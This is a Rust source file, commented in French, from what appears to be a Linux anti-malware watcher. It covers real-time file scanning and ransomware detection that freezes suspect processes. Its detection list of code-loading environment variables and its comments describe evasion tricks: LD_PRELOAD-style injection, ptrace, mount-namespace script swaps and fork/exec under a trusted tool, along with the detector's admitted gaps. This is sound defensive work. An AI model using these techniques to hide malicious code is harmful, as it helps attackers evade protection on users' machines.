    // secondes de lectures (`LECTURES_PAR_SECONDE`) dans un tour à cheval sur deux, plus le reste. La limite douce
    // de systemd (1024 descripteurs) serait trop juste ; la dure le permet.
    let _ = crate::reseau::scan::limite_connexions(
        usize::try_from(LECTURES_PAR_SECONDE)
            .unwrap_or(usize::MAX)
            .saturating_mul(4),
    );
    let avant = lire_etat();
    let mut etat = Etat {
        pid: std::process::id(),
        depuis: maintenant(),
        battement: maintenant(),
        // Un redémarrage (Restart=on-failure, mise à jour, « rancongiciel on ») ne doit pas oublier un programme resté
        // gelé : seul ce fichier permet à « off » ou au retrait de le reprendre. Un PID mort, ou repris par un
        // processus qui n'est pas gelé, est écarté.
        pids_geles: encore_geles(avant.as_ref().map_or_default(|e| e.pids_geles.clone())),
        // Gardé tel quel jusqu'à ce que la relecture du démarrage soit finie : un arrêt pendant elle repartira du
        // même point.
        fichiers_a_jour: avant.as_ref().map_or(0, |e| e.fichiers_a_jour),
        // Une perte abandonnée (dossier trop grand) reste dite après un redémarrage, et y est retentée.
        fichiers: fichiers::Releve {
            abandons: avant.as_ref().map_or_default(|e| e.fichiers.abandons.clone()),
            abandons_chemins: avant.as_ref().map_or_default(|e| e.fichiers.abandons_chemins.clone()),
            ..fichiers::Releve::default()
        },
        ..Etat::default()
    };
    let refuser = |etat: &mut Etat, raison: String| {
        eprintln!("{raison}");
        etat.raison_arret = Some(raison);
        ecrire_etat(etat);
        SORTIE_REFUS
    };
    if root() {
        return refuser(
            &mut etat,
            tr!(
                "Le veilleur ne tourne jamais en root : il se pose pour un compte ordinaire.",
                "The watcher never runs as root: it is set up for an ordinary account."
            )
            .to_string(),
        );
    }
    if let Some(r) = release_du_noyau()
        && noyau_suffisant(&r) == Some(false)
    {
        return refuser(&mut etat, noyau_trop_ancien(&r));
    }
    // Avant l'ouverture : un arrêt pendant l'attente de l'accusé ou la lecture de /proc tuerait sinon le processus
    // par l'action par défaut du signal, sans le désabonnement.
    ecouter_les_signaux();
    let mut v = match Veilleur::ouvrir() {
        Ok(v) => v,
        Err(refus) => {
            let raison = refus.raison();
            eprintln!("{raison}");
            etat.raison_arret = Some(raison);
            ecrire_etat(&etat);
            return refus.sortie();
        }
    };
    etat.tampon = v.tampon();
    etat.sans_prises = v.prises.as_ref().err().map(Refus::raison);
    // Montages illisibles : rien ne prouve que tout est vu.
    etat.masque = crate::socle::lire_texte("/proc/self/mounts").map_or(true, |m| super::dissimulation::proc_masque(&m));
    let (mut serveurs, absentes) = crate::protection::sortantes::serveurs_gardes();
    etat.listes = (!absentes.is_empty()).then(|| absentes.join(" ; "));
    etat.en_pause = crate::protection::temps_reel::coupure().is_some();
    v.lire = !etat.en_pause;
    ecrire_etat(&etat);
    let mut debit = Debit::default();
    let mut fichiers = crate::protection::sources::Fichiers::recentes();
    let mut empreintes_relues = Instant::now();
    // Allumé par une version d'avant (ses marques, rien de noté) : noté voulu dès le démarrage, sans attendre un
    // bilan. Sa marque effacée ensuite ne le coupe plus au démarrage suivant.
    adopter_les_marques();
    // La veille des dossiers personnels, si elle est voulue (accord séparé, dans le même « on »).
    let mut rancon = construire_veille(&mut etat);
    // Le temps réel des fichiers : refusé (noyau, fanotify, marques), il est dit, et le reste du veilleur continue.
    let mut surveillance = demarrer_fichiers(&mut etat);
    ecrire_etat(&etat);
    let (mut minute, mut quart) = (Instant::now(), Instant::now());
    let mut par_heure = NonVerifiesParHeure::default();
    let sortie = loop {
        if ARRET.load(Ordering::SeqCst) {
            etat.raison_arret = Some(tr!("arrêt demandé", "stop requested").to_string());
            break 0;
        }
        let vus = match v.tour(Duration::from_secs(1)) {
            Ok(vus) => vus,
            Err(e) => {
                etat.raison_arret = Some(trf!(
                    "erreur de lecture du noyau ({})",
                    "kernel read error ({})",
                    std::io::Error::from_raw_os_error(e)
                ));
                break 1;
            }
        };
        // En pause, ce qui arrive est lu puis jeté : rien n'est noté ni notifié.
        if !etat.en_pause {
            for vu in vus {
                // R7 : l'effacement des copies de secours, vu dans le flux des processus, nourrit la veille.
                if let (Some(r), Vu::Lance(l)) = (rancon.as_mut(), &vu)
                    && let Lecture::Complet(p) = &l.lecture
                    && crate::protection::rancongiciel::copies::effacement(p, Os::Linux).is_some()
                {
                    r.noter_copies(Copies::SessionHorsRafale);
                }
                traiter(vu, &mut etat, &mut debit, &serveurs, &mut fichiers);
            }
            if let Some(r) = rancon.as_mut() {
                tour_rancon(r, &mut etat, &mut debit);
            }
            if let Some(s) = surveillance.as_mut() {
                tour_fichiers(s, &mut debit);
            }
            if let Some(n) = debit.resume(maintenant()) {
                tableau::noter_alerte(
                    Genre::Veilleur,
                    tr!(
                        "Vanguard : veilleur, alertes en rafale",
                        "Vanguard: watcher, burst of alerts"
                    ),
                    &trf!(
                        "{n} autre(s) alerte(s) du veilleur non notée(s), pour ne pas inonder le journal : lancez « vanguard audit » pour un bilan complet.",
                        "{n} other watcher alert(s) not noted, so as not to flood the log: run “vanguard audit” for a full check."
                    ),
                );
            }
        } else if let Some(r) = rancon.as_mut() {
            // En pause, les changements de fichiers sont jetés comme les lancements : le canal ne gonfle pas, et rien
            // ne se tasse dans une même fenêtre au retour.
            r.jeter();
        }
        if etat.en_pause
            && let Some(s) = surveillance.as_ref()
        {
            // Ce que l'examinateur rendait encore au moment de la coupure : compté non vérifié, sans suite.
            while s.recevoir().is_some() {
                s.noter_en_pause();
            }
        }
        if minute.elapsed() >= Duration::from_mins(1) {
            minute = Instant::now();
            etat.en_pause = crate::protection::temps_reel::coupure().is_some();
            v.lire = !etat.en_pause;
            if let Some(s) = surveillance.as_ref() {
                s.mettre_en_pause(etat.en_pause);
                etat.fichiers = s.releve();
                if let Some(t) = s.vu_jusqu_a() {
                    etat.fichiers_a_jour = t;
                }
                if let Some(n) = par_heure.tour(&etat.fichiers, maintenant()) {
                    alerter_non_verifies(n, &mut debit, &mut etat);
                }
            }
            etat.battement = maintenant();
            etat.non_haches = etat
                .non_haches
                .saturating_add(u64::try_from(fichiers.prendre_non_haches()).unwrap_or(u64::MAX));
            ecrire_etat(&etat);
        }
        if quart.elapsed() >= Duration::from_mins(15) {
            quart = Instant::now();
            let (nouveaux, absentes) = crate::protection::sortantes::serveurs_gardes();
            serveurs = nouveaux;
            etat.listes = (!absentes.is_empty()).then(|| absentes.join(" ; "));
        }
        // Les empreintes récentes, rafraîchies chaque jour par la surveillance : relues toutes les 6 heures.
        if empreintes_relues.elapsed() >= Duration::from_hours(6) {
            empreintes_relues = Instant::now();
            etat.non_haches = etat
                .non_haches
                .saturating_add(u64::try_from(fichiers.prendre_non_haches()).unwrap_or(u64::MAX));
            fichiers = crate::protection::sources::Fichiers::recentes();
        }
    };
    // Le désabonnement part ici, avant l'état final.
    drop(v);
    if let Some(s) = surveillance.take() {
        etat.fichiers = s.releve();
        if let Some(t) = s.vu_jusqu_a() {
            etat.fichiers_a_jour = t;
        }
        drop(s);
    }
    etat.battement = maintenant();
    etat.non_haches = etat
        .non_haches
        .saturating_add(u64::try_from(fichiers.prendre_non_haches()).unwrap_or(u64::MAX));
    ecrire_etat(&etat);
    sortie
}

// ───────────────────────────── Temps réel des fichiers ─────────────────────────────

/// Marque les dossiers où arrivent les menaces et démarre leur examen ; met à jour l'état (en marche, ou pourquoi
/// pas). Les sources du moteur sont celles du temps réel (`moteur::sources_du_temps_reel` : le veilleur tient en
/// 128 Mo, sans la base ClamAV ni la liste complète de MalwareBazaar), chargées dans le fil de l'examinateur.
fn demarrer_fichiers(etat: &mut Etat) -> Option<fichiers::Surveillance> {
    let sonde = super::fanotify::sonder();
    let unite = (sonde != super::fanotify::Sonde::Permis)
        .then(|| std::fs::read_to_string(fichier_unite()).ok())
        .flatten();
    // Les pertes abandonnées d'avant (dossiers trop grands) : retentées si le temps réel démarre, gardées sinon,
    // pour le démarrage suivant.
    let abandons = std::mem::take(&mut etat.fichiers.abandons);
    let abandons_chemins = std::mem::take(&mut etat.fichiers.abandons_chemins);
    // Coupé par le filtre ou sans sonde : la personne avait dit oui au temps réel, le bilan le redit.
    if let Err(coupure) = fanotify_permis(&sonde, unite.as_deref()) {
        let cause = coupure.cause();
        eprintln!("{cause}");
        etat.fichiers = fichiers::Releve {
            sans: Some(cause),
            coupure: Some(coupure),
            abandons,
            abandons_chemins,
            ..fichiers::Releve::default()
        };
        return None;
    }
    let demarre = fichiers::Surveillance::demarrer(
        fichiers::a_surveiller(),
        Box::new(crate::protection::moteur::sources_du_temps_reel),
        Some(relire_depuis(etat.fichiers_a_jour, maintenant())),
    );
    match demarre {
        Ok(mut s) => {
            s.reprendre_abandons(&abandons, &abandons_chemins);
            s.mettre_en_pause(etat.en_pause);
            etat.fichiers = s.releve();
            Some(s)
        }
        Err(raison) => {
            eprintln!("{raison}");
            etat.fichiers = fichiers::Releve {
                sans: Some(raison.0),
                abandons,
                abandons_chemins,
                ..fichiers::Releve::default()
            };
            None
        }
    }
}

/// D'où relire les dossiers au démarrage : un peu avant le dernier moment où le temps réel était à jour (une horloge
/// qui hésite, un fichier écrit juste avant l'arrêt), sept jours au plus ; jamais noté (première fois, état perdu ou
/// illisible) : les sept derniers jours. Un moment dans le futur (horloge reculée depuis) ne cache rien : borné à
/// maintenant moins la marge.
fn relire_depuis(a_jour: i64, maintenant: i64) -> i64 {
    let plus_tot = maintenant.saturating_sub(fichiers::RELECTURE_MAX);
    if a_jour <= 0 {
        return plus_tot;
    }
    a_jour
        .min(maintenant)
        .saturating_sub(fichiers::MARGE_RELECTURE)
        .max(plus_tot)
}

/// Le temps réel des fichiers peut-il ouvrir fanotify ? La sonde (`fanotify::sonder`) a essayé dans un enfant, sous le
/// filtre que le noyau applique vraiment à ce processus : un appel interdit tuerait tout le veilleur (SIGSYS), avec
/// les lancements, les connexions et la veille anti-rançongiciel. Refusé, le reste continue et le temps réel des
/// fichiers dit pourquoi. L'unité posée (`unite`, lue seulement après un refus) ne sert qu'à nommer la cause.
fn fanotify_permis(sonde: &super::fanotify::Sonde, unite: Option<&str>) -> Result<(), fichiers::Coupure> {
    use super::fanotify::Sonde;
    use fichiers::Coupure as C;
    let ligne = format!("SystemCallFilter={}", super::fanotify::FILTRE_APPELS);
    Err(match (sonde, unite) {
        (Sonde::Permis, _) => return Ok(()),
        (Sonde::NonVerifie(r), _) => C::NonVerifie(r.clone()),
        (Sonde::Interdit, None) => C::UniteAbsente,
        (Sonde::Interdit, Some(u)) if !notre_unite(u) => C::UniteEtrangere,
        (Sonde::Interdit, Some(u)) if u.lines().any(|l| l.trim() == ligne) => C::PasRechargee,
        (Sonde::Interdit, Some(_)) => C::VersionAvant,
    })
}

/// La clé du débit d'une menace du temps réel : le même contenu au même endroit n'est dit qu'une fois en 6 heures.
fn cle_de_fichier(x: &fichiers::Examine) -> String {
    let hex = x
        .resultat
        .sha256
        .as_ref()
        .map_or_default(crate::protection::empreintes::hex);
    format!("fichier-en-direct|{hex}|{}", x.chemin.display())
}

/// Un tour du temps réel des fichiers : la suite de chaque menace examinée, au débit du veilleur.
fn tour_fichiers(s: &mut fichiers::Surveillance, debit: &mut Debit) {
    use crate::protection::blocage::en_direct::{self, Annonce};
    use crate::protection::moteur::Verdict as V;
    while let Some(x) = s.recevoir() {
        let grave = matches!(x.resultat.verdict(), V::Certain(..) | V::Famille(..));
        let annonce = match debit.decider(&cle_de_fichier(&x), grave, maintenant()) {
            Decision::Noter { notifier: true } => Annonce::Notifier,
            Decision::Noter { notifier: false } => Annonce::Noter,
            Decision::Repete | Decision::Taire => Annonce::Taire,
        };
        let fait = en_direct::fichier_en_direct(&x.chemin, &x.ou, &x.resultat, annonce, Some(x.identite));
        s.noter_suite(fait);
    }
}

// ───────────────────────────── Veille anti-rançongiciel ─────────────────────────────

/// Construit la veille des dossiers personnels si elle est voulue ; met à jour l'état (en marche, ou pourquoi pas).
fn construire_veille(etat: &mut Etat) -> Option<veille::Veille> {
    if !rancon_voulu() {
        return None;
    }
    let reglages = Reglages::charger();
    let mut dossiers = crate::protection::pieges::dossiers_a_veiller();
    // Garder les dossiers demandés qui manquent. L'inscription signale ce qu'elle ne peut pas suivre.
    dossiers.extend(reglages.dossiers_en_plus.iter().map(PathBuf::from));
    dossiers.sort();
    dossiers.dedup();
    let pieges: HashSet<PathBuf> = crate::protection::pieges::chemins_poses().into_iter().collect();
    if let Some(v) = veille::Veille::demarrer(&dossiers, pieges) {
        etat.rancon_actif = true;
        etat.rancon_sans = v.reserve();
        Some(v)
    } else {
        etat.rancon_actif = false;
        etat.rancon_sans = Some(
            tr!(
                "surveillance des fichiers indisponible (aucun dossier à suivre, ou inotify saturé)",
                "file watching unavailable (no folder to watch, or inotify exhausted)"
            )
            .to_string(),
        );
        None
    }
}

/// Un tour de la veille des fichiers : vider le canal, juger la fenêtre, puis alerter ou (quasi certain) geler et
/// arrêter.
fn tour_rancon(v: &mut veille::Veille, etat: &mut Etat, debit: &mut Debit) {
    v.absorber();
    etat.rancon_changements = v.changements_vus;
    etat.rancon_sans = v.reserve();
    etat.rancon_perdus = etat.rancon_perdus.saturating_add(v.prendre_perdus());
    let maintenant_i = Instant::now();
    let (s, reecrits) = v.signaux(maintenant_i);
    // L'attribution (deux relevés à ~1 s) n'a lieu que si tout le reste atteint déjà le quasi-certain : rare, et elle
    // seule justifie son coût.
    let (attribution_sure, groupe) = if score::juger(&s, true) == Verdict::QuasiCertain {
        match veille::attribuer(v, &reecrits) {
            Attribution::Une { groupe, ecrivains } => (true, Some((groupe, ecrivains))),
            Attribution::Plusieurs | Attribution::Aucune => (false, None),
        }
    } else {
        (false, None)
    };
    match score::juger(&s, attribution_sure) {
        Verdict::Calme => {}
        Verdict::QuasiCertain => {
            if let Some((g, ecrivains)) = groupe {
                let permis = crate::protection::blocage::arret_automatique_programmes_permis();
                repondre_quasi_certain(g, &ecrivains, &s, etat, debit, permis);
            }
        }
        verdict => alerter_rafale(verdict, &s, debit),
    }
}

/// Le programme d'un groupe : son nom court et son chemin, lus maintenant.
fn programme_du_groupe(pid: u32) -> (String, Option<PathBuf>) {
    let nom = crate::socle::processus::nom_court(pid).unwrap_or_default();
    let chemin = crate::socle::processus::programme(pid).map(|c| {
        PathBuf::from(
            c.to_string_lossy()
                .strip_suffix(" (deleted)")
                .unwrap_or(&c.to_string_lossy())
                .to_string(),
        )
    });
    (nom, chemin)
}

/// Au plus autant d'octets de `/proc/<pid>/cmdline` relus pour trouver le script d'un interpréteur : au-delà, le script
/// n'est pas lu (`NonLie::Script`).
const CMDLINE_RANCON: u64 = 64 << 10;

/// Un programme qui en fait tourner un autre sans en être l'interpréteur connu (`designes::script_lance`) : le chargeur
/// dynamique (« ld-linux-x86-64.so.2 /tmp/x »), wine (un .exe), qemu, box64, electron (ELECTRON_RUN_AS_NODE en fait un
/// node). Reconnus à leur nom de fichier : un choix posé sur eux vaudrait pour tout ce qu'ils lancent.
fn porteur(nom: &str) -> bool {
    [
        "ld-linux", "ld-musl", "ld.so", "ld-2.", "wine", "qemu-", "box64", "box86", "electron",
    ]
    .iter()
    .any(|p| nom.starts_with(p))
}

/// Un script qui en fait tourner un autre dans le même processus (ipython, npm, tsx, pytest, coverage) : la clé
/// lierait le lanceur, pas le script qu'il lit ensuite. Reconnu à son nom de fichier, ou à son paquet
/// (`node_modules/<paquet>/…`).
fn script_porteur(reel: &std::path::Path) -> bool {
    const NOMS: &[&str] = &[
        "ipython",
        "jupyter",
        "pytest",
        "py.test",
        "coverage",
        "npm-cli.js",
        "npx-cli.js",
        "yarn.js",
        "yarn.cjs",
        "pnpm.cjs",
        "pnpm.js",
        "tsx",
        "ts-node",
        "nodemon",
    ];
    const PAQUETS: &[&str] = &["npm", "yarn", "pnpm", "tsx", "ts-node", "nodemon"];
    let nom = reel.file_name().map_or_default(|n| n.to_string_lossy());
    let parties: Vec<_> = reel.components().map(|c| c.as_os_str().to_string_lossy()).collect();
    // Le nom exact, ou suivi d'un chiffre, d'un « - » ou d'un « . » (ipython3, pytest-3, tsx.js) : « coverage_sauve.py »
    // ou « tsxport.js » ne sont pas des lanceurs.
    let lanceur = |n: &str| {
        nom.strip_prefix(n).is_some_and(|reste| {
            reste
                .chars()
                .next()
                .is_none_or(|c| c.is_ascii_digit() || c == '-' || c == '.')
        })
    };
    NOMS.iter().any(|n| lanceur(n))
        || parties
            .windows(2)
            .any(|p| matches!(p, [a, b] if a == "node_modules" && PAQUETS.iter().any(|x| b == x)))
}

/// Les variables connues qui font charger ou lancer du code par un programme ou son interpréteur sans changer ni son
/// fichier ni son script : un choix posé sur la clé exacte tairait ce code. PS4 et SHELLOPTS : avec « -x » (une
/// option permise, `designes`), bash exécute ce que PS4 contient.
/// raccourci : une liste de variables connues, pas toutes celles qu'un programme peut lire ; à compléter quand un
/// interpréteur suivi en lit une autre.
pub(crate) const VARIABLES_DE_CHARGEMENT: &[&str] = &[
    "LD_PRELOAD",
    "LD_AUDIT",
    "LD_LIBRARY_PATH",
    "BASH_ENV",
    "ENV",
    "ZDOTDIR",
    "PS4",
    "SHELLOPTS",
    "BASHOPTS",
    "PYTHONPATH",
    "PYTHONSTARTUP",
    "PYTHONHOME",
    "PYTHONINSPECT",
    "PYTHONUSERBASE",
    "PYTHONPYCACHEPREFIX",
    "NODE_OPTIONS",
    "NODE_PATH",
    "ELECTRON_RUN_AS_NODE",
    "PERL5OPT",
    "PERL5LIB",
    "PERLLIB",
    "RUBYOPT",
    "RUBYLIB",
    "JAVA_TOOL_OPTIONS",
    "_JAVA_OPTIONS",
    "JDK_JAVA_OPTIONS",
    "CLASSPATH",
    "GCONV_PATH",
    "OPENSSL_CONF",
    "PHPRC",
    "PHP_INI_SCAN_DIR",
];

/// Les débuts de nom qui font charger du code : une fonction exportée par bash (« BASH_FUNC_nom%% » remplace une
/// commande du script), le code de démarrage de lua (LUA_INIT, LUA_INIT_5_4).
const PREFIXES_DE_CHARGEMENT: &[&str] = &["BASH_FUNC_", "LUA_INIT"];

/// Au plus autant d'octets de `/proc/<pid>/environ` relus ; au-delà, l'environnement n'est pas jugé (`NonLie`).
const ENVIRON_RANCON: u64 = 256 << 10;

/// Pur : l'environnement `environ` (`/proc/<pid>/environ` : « NOM=valeur » séparés par des zéros) pose-t-il une
/// variable de chargement (`VARIABLES_DE_CHARGEMENT`), même vide ?
fn charge_du_code(environ: &[u8]) -> bool {
    environ.split(|&o| o == 0).any(|v| {
        let nom = v.split(|&o| o == b'=').next().unwrap_or_default();
        VARIABLES_DE_CHARGEMENT.iter().any(|x| x.as_bytes() == nom)
            || PREFIXES_DE_CHARGEMENT.iter().any(|x| nom.starts_with(x.as_bytes()))
    })
}

/// Pur : le `TracerPid` de `/proc/<pid>/status` ; `None` : absent ou illisible.
fn traceur(status: &str) -> Option<u32> {
    status
        .lines()
        .find_map(|l| l.strip_prefix("TracerPid:"))
        .and_then(|v| v.trim().parse().ok())
}

/// Le code qui tourne dans `pid` peut-il être un autre que son fichier et son script ? Une variable de chargement, un
/// traceur (par ptrace, un parent injecte ce qu'il veut), ou l'un des deux illisible (sens sûr).
/// raccourci : l'environnement se lit tel que le processus le garde, et il peut le réécrire après son départ (comme ses
/// arguments) : un durcissement, pas une preuve. Seul un débogueur encore attaché se voit : du code écrit dans la
/// mémoire du programme par son parent (ptrace puis détaché, `/proc/<pid>/mem`, `process_vm_writev`) ne se voit pas. À
/// améliorer par un relevé fait au lancement (fanotify), s'il vient.
fn chargement_non_lie(pid: u32) -> bool {
    use std::io::Read;
    let mut environ = Vec::new();
    let lu = std::fs::File::open(format!("/proc/{pid}/environ"))
        .and_then(|f| f.take(ENVIRON_RANCON).read_to_end(&mut environ));
    if lu.is_err() || u64::try_from(environ.len()).map_or(true, |n| n >= ENVIRON_RANCON) {
        return true;
    }
    let Ok(status) = crate::socle::lire_texte(format!("/proc/{pid}/status")) else {
        return true;
    };
    charge_du_code(&environ) || traceur(&status) != Some(0)
}

/// `pid` voit-il les fichiers comme Vanguard (le même espace de montage) ? Sinon un chemin y désigne un autre fichier
/// (`unshare -m` puis `mount --bind` d'un script piégé sur celui qui est déclaré normal). Illisible : non.
fn meme_vue(pid: u32) -> bool {
    match (
        std::fs::read_link("/proc/self/ns/mnt"),
        std::fs::read_link(format!("/proc/{pid}/ns/mnt")),
    ) {
        (Ok(a), Ok(b)) => a == b,
        _ => false,
    }
}

/// L'objet de la clé d'une alerte de rançongiciel pour le processus `pid` : le programme exact qui tourne
/// (`normales::objet_rancon_exact` : son chemin et l'empreinte de son inode, et pour un interpréteur le script lu, ses
/// liens suivis, et son empreinte), seul objet qu'un choix « normal » peut taire ; sinon un objet non lié
/// (`normales::NonLie`), qui ne se déclare jamais normal : programme illisible ou trop gros (64 Mio, 2 s par
/// empreinte), effacé ou remplacé depuis son lancement, porteur d'un autre (`porteur`, lanceur, `script_porteur`),
/// interpréteur sans script lisible (code dans la ligne, module, script effacé, arguments de plus de 64 Kio), code
/// chargé à côté (`chargement_non_lie`), ou vu autrement (autre espace de montage, fichier final servi par FUSE ; un
/// lien ou un dossier servi par FUSE sur le chemin du script se résout avant : même limite que le script remplacé puis
/// remis). Le choix ne vaut que si toute la lignée a cet objet (`lignee_normale`).
/// raccourci : la clé lie deux fichiers, celui du programme et celui du script, tels que Vanguard les trouve au moment
/// de l'alerte ; pas les arguments (un outil général déclaré normal, gpg ou 7z, se tait quoi qu'on lui fasse
/// chiffrer), pas les modules ni bibliothèques chargés ensuite. Le script vient des arguments
/// (`/proc/<pid>/cmdline`), que le processus peut réécrire (setproctitle) ; un script relatif se lit depuis le dossier
/// courant d'au moment de l'alerte (un `chdir` après le départ le change) ; un script remplacé le temps du lancement
/// puis remis donne l'empreinte de celui remis. Un interpréteur ou un lanceur que Vanguard ne reconnaît pas à son nom
/// (une copie de python renommée) est lié sans script. Le noyau n'atteste que le programme. À améliorer en liant aussi
/// un descripteur ouvert du script (`/proc/<pid>/fd`), quand l'interpréteur le garde (bash le fait, python non).
fn objet_rancon(pid: u32) -> String {
    use crate::protection::normales::{NonLie, objet_rancon_exact, objet_rancon_non_lie};
    use crate::protection::sources::{DELAI_VEILLEUR, TAILLE_MAX_VEILLEUR};
    let Some(lien) = crate::socle::processus::programme(pid) else {
        return objet_rancon_non_lie(NonLie::Illisible, &format!("pid:{pid}"));
    };
    let lien = lien.to_string_lossy().into_owned();
    if let Some(efface) = lien.strip_suffix(" (deleted)") {
        return objet_rancon_non_lie(NonLie::Efface, efface);
    }
    let non_lie = |cause| objet_rancon_non_lie(cause, &lien);
    // Un octet qui n'est pas de l'UTF-8 (U+FFFD) : deux chemins différents s'écriraient pareil.
    if !lien.starts_with('/') || lien.contains(char::REPLACEMENT_CHARACTER) {
        return non_lie(NonLie::Illisible);
    }
    let nom = lien.rsplit('/').next().unwrap_or_default();
    if porteur(nom) {
        return non_lie(NonLie::Porteur);
    }
    if !meme_vue(pid) {
        return non_lie(NonLie::Vue);
    }
    if chargement_non_lie(pid) {
        return non_lie(NonLie::Chargement);
    }
    let empreinte = match crate::socle::processus::tenir(pid)
        .and_then(|t| crate::protection::sources::empreinte_lancee(&t, TAILLE_MAX_VEILLEUR, DELAI_VEILLEUR))
    {
        Some(Ok(e)) => e,
        Some(Err(_)) => return non_lie(NonLie::Vue),
        None => return non_lie(NonLie::Illisible),
    };
    // Relu après le hachage : un fichier effacé ou remplacé entre-temps a l'inode haché, plus son chemin.
    if crate::socle::processus::programme(pid).map(|p| p.to_string_lossy().into_owned()) != Some(lien.clone()) {
        return non_lie(NonLie::Efface);
    }
    if crate::machine::linux::designes::interpreteur(&lien).is_none()
        && !crate::machine::linux::designes::lanceur(&lien)
    {
        return objet_rancon_exact(&lien, &empreinte, None);
    }
    let Some(args) = arguments_bornes(pid) else {
        return non_lie(NonLie::Script);
    };
    let mot = match crate::machine::linux::designes::script_lance(&lien, args.get(1..).unwrap_or_default()) {
        Ok(Some(mot)) => mot.to_string(),
        Ok(None) => return objet_rancon_exact(&lien, &empreinte, None),
        Err(crate::machine::linux::designes::Flou::Lanceur) => return non_lie(NonLie::Porteur),
        Err(_) => return non_lie(NonLie::Script),
    };
    // Le script tel que le processus le voit : par sa racine (`/proc/<pid>/root`, un chroot compris) ou son dossier
    // courant (`/proc/<pid>/cwd`), ses liens suivis ; `vu` est le même chemin écrit comme Vanguard le lit.
    let (vu, par_lui) = if mot.starts_with('/') {
        (PathBuf::from(&mot), PathBuf::from(format!("/proc/{pid}/root{mot}")))
    } else {
        match std::fs::read_link(format!("/proc/{pid}/cwd")) {
            Ok(d) if !d.to_string_lossy().ends_with(" (deleted)") => {
                (d.join(&mot), PathBuf::from(format!("/proc/{pid}/cwd")).join(&mot))
            }
            _ => return non_lie(NonLie::Script),
        }
    };
    // /proc et /dev désignent un fichier selon le processus qui les lit : Vanguard lirait le sien.
    let mouvant = |c: &std::path::Path| c.starts_with("/proc") || c.starts_with("/dev");
    if mouvant(&vu) {
        return non_lie(NonLie::Script);
    }
    match crate::protection::sources::chemin_et_empreinte(par_lui, TAILLE_MAX_VEILLEUR, DELAI_VEILLEUR) {
        Some(Ok((reel, _))) if script_porteur(&reel) => non_lie(NonLie::Porteur),
        Some(Ok((reel, e))) if !mouvant(&reel) && !reel.to_string_lossy().contains(char::REPLACEMENT_CHARACTER) => {
            objet_rancon_exact(&lien, &empreinte, Some((&reel.to_string_lossy(), &e)))
        }
        Some(Err(_)) => non_lie(NonLie::Vue),
        _ => non_lie(NonLie::Script),
    }
}

/// Au plus autant de membres d'une lignée relus pour un choix « normal » (chacun haché, 2 s au plus par empreinte) :
/// au-delà, la lignée n'est pas déclarée normale (sens sûr).
const LIGNEE_NORMALE_MAX: usize = 32;

/// Les membres vivants de la lignée de `groupe` (`veille::lignee_de`), zombies retirés.
fn membres_vivants(groupe: u32) -> Vec<u32> {
    veille::lignee_de(groupe)
        .into_iter()
        .map(|(pid, _, _)| pid)
        .filter(|&pid| !crate::socle::processus::est_zombie(pid))
        .collect()
}

/// L'objet de l'alerte de la lignée de `groupe`, et si un choix « normal » la tait : seulement si l'objet de la racine
/// (`objet_rancon`) est déclaré normal ET que chaque membre vivant de sa lignée (`veille::lignee_de` : elle et ses
/// descendants, zombies sautés) a le même objet exact, ET que chaque écrivain de l'attribution (`ecrivains`) et chaque
/// membre gelé (`geles`, sous la protection active) est encore parmi ces membres vivants. Sinon un programme du compte
/// se placerait sous un programme déclaré normal (un `fork`, puis l'`exec` de l'outil voulu dans le parent) et
/// chiffrerait dans l'enfant, tu ; ou l'enfant qui chiffre quitterait la lignée (son parent intermédiaire mort entre
/// l'attribution et le gel) ; ou un aide du même compte le tuerait pendant le gel, avant le jugement (relecture ES-1
/// passe 3, gel-1) : un écrivain mort, zombie ou parti n'a plus d'objet à vérifier, donc ne tait rien. Le saut des
/// zombies ne vaut que pour les non-écrivains (un enfant fini avant tout cela, sans rien écrire). Une lignée mêlée
/// sous une racine déclarée normale a son propre objet (`normales::objet_rancon_lignee`), qui ne se déclare jamais
/// normal : sous celui de la racine, déclaré, son alerte serait tue. Sens sûr voulu : un outil voulu dont un enfant
/// qui a écrit finit juste avant le jugement est alerté (gelé puis arrêté sous la protection active).
/// raccourci : les écrivains sont des numéros seuls : un écrivain mort et récolté dont le numéro est repris, avant le
/// jugement, par un nouveau membre de la lignée au même objet exact passe pour lui (il faut que le numéro revienne
/// dans cette lignée, en quelques secondes). À lier chaque écrivain à son départ (`processus::debut`, relevé avec
/// l'attribution) au prochain lot du veilleur.
fn lignee_normale(groupe: u32, ecrivains: &[u32], geles: &[u32]) -> (String, bool) {
    let objet = objet_rancon(groupe);
    let cle = crate::protection::normales::cle_veilleur(&format!("rancongiciel|{objet}"));
    if !crate::protection::normales::est_normale(&cle) {
        return (objet, false);
    }
    let membres = membres_vivants(groupe);
    let tous = ecrivains.iter().chain(geles).all(|e| membres.contains(e))
        && membres.len() <= LIGNEE_NORMALE_MAX
        && membres.iter().all(|&pid| pid == groupe || objet_rancon(pid) == objet);
    if tous {
        (objet, true)
    } else {
        (crate::protection::normales::objet_rancon_lignee(&objet), false)
    }
}

/// Un membre d'une lignée tel qu'il était quand elle a été jugée normale : son numéro, son départ, l'inode qu'il
/// tourne et ses arguments. Un `exec` garde le départ, pas l'inode ni (sauf réécrits exprès) les arguments.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct MembreVu {
    pid: u32,
    debut: Option<u64>,
    exe: Option<(u64, u64)>,
    arguments: Option<Vec<String>>,
}

/// Les membres vivants de la lignée de `groupe`, relus (`MembreVu`), rangés par numéro.
fn lignee_vue(groupe: u32) -> Vec<MembreVu> {
    use std::os::unix::fs::MetadataExt;
    let mut vus: Vec<MembreVu> = membres_vivants(groupe)
        .into_iter()
        .map(|pid| MembreVu {
            pid,
            debut: crate::socle::processus::debut(pid),
            exe: std::fs::metadata(format!("/proc/{pid}/exe"))
                .ok()
                .map(|m| (m.dev(), m.ino())),
            arguments: arguments_bornes(pid),
        })
        .collect();
    vus.sort_by_key(|m| m.pid);
    vus
}

/// Une lignée jugée normale et reprise (protection active) : retenue le temps de la fenêtre des changements
/// (`fenetre::FENETRE`), elle n'est pas regelée à chaque tour tant qu'elle reste la même. Chaque gel interrompt un
/// travail lancé d'un terminal (il y passe en arrière-plan), et chaque reprise se note.
#[derive(Debug, Clone)]
pub(crate) struct LigneeTue {
    racine: u32,
    /// La clé des normales qui l'a tue (`lignee_normale`) : un choix retiré ou échu la fait rejuger au tour suivant.
    cle: String,
    membres: Vec<MembreVu>,
    jusqu: Instant,
}

impl LigneeTue {
    /// La lignée de `racine` est-elle encore celle jugée normale, à temps : mêmes membres (numéro, départ, inode,
    /// arguments), chaque écrivain de l'attribution parmi eux, et son choix « normal » toujours là ?
